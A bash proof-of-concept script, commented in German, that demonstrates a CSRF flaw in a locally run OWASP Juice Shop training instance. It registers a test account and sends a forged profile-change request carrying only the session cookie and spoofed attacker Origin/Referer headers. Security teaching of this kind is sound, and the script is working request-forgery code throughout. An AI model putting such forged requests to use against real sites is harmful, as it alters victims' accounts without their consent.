#!/usr/bin/env bash
# Reproduzierbarer CSRF-Nachweis gegen OWASP Juice Shop (nur lokal!).
# Voraussetzung: docker run -d -p 3000:3000 bkimminich/juice-shop
# Zeigt: der POST /profile-Endpunkt besitzt keinen CSRF-Schutz.
set -euo pipefail
B="${1:-http://localhost:3000}"
EMAIL="opfer$(date +%s)@demo.test"; PW="Passwort123!"

echo "1) Opferkonto registrieren und anmelden"
curl -s "$B/api/Users/" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"$PW\",\"passwordRepeat\":\"$PW\",\"securityQuestion\":{\"id\":1},\"securityAnswer\":\"x\"}" -o /dev/null
TOKEN=$(curl -s "$B/rest/user/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"$PW\"}" \
  | python3 -c "import sys,json;print(json.load(sys.stdin)['authentication']['token'])")

vorher=$(curl -s -b "token=$TOKEN" "$B/profile" | grep -oE 'name="username" value="[^"]*"')
echo "   Benutzername vorher: $vorher"

echo "2) Gefaelschter Request wie von einer fremden Seite:"
echo "   - nur das Session-Cookie wird mitgeschickt (Browser haengt es automatisch an)"
echo "   - KEIN Authorization-Header, KEIN CSRF-Token"
echo "   - Origin/Referer zeigen auf den Angreifer"
status=$(curl -s -o /dev/null -w "%{http_code}" -b "token=$TOKEN" \
  -H "Origin: http://angreifer.evil" -H "Referer: http://angreifer.evil/gewinnspiel.html" \
  --data "username=CSRF_Pwned" "$B/profile")
echo "   HTTP-Status der Faelschung: $status"

nachher=$(curl -s -b "token=$TOKEN" "$B/profile" | grep -oE 'name="username" value="[^"]*"')
echo "   Benutzername nachher: $nachher"
[ "$vorher" != "$nachher" ] && echo "=> ANGRIFF ERFOLGREICH: Zustand ohne Zutun des Opfers geaendert." \
  || echo "=> abgewehrt"
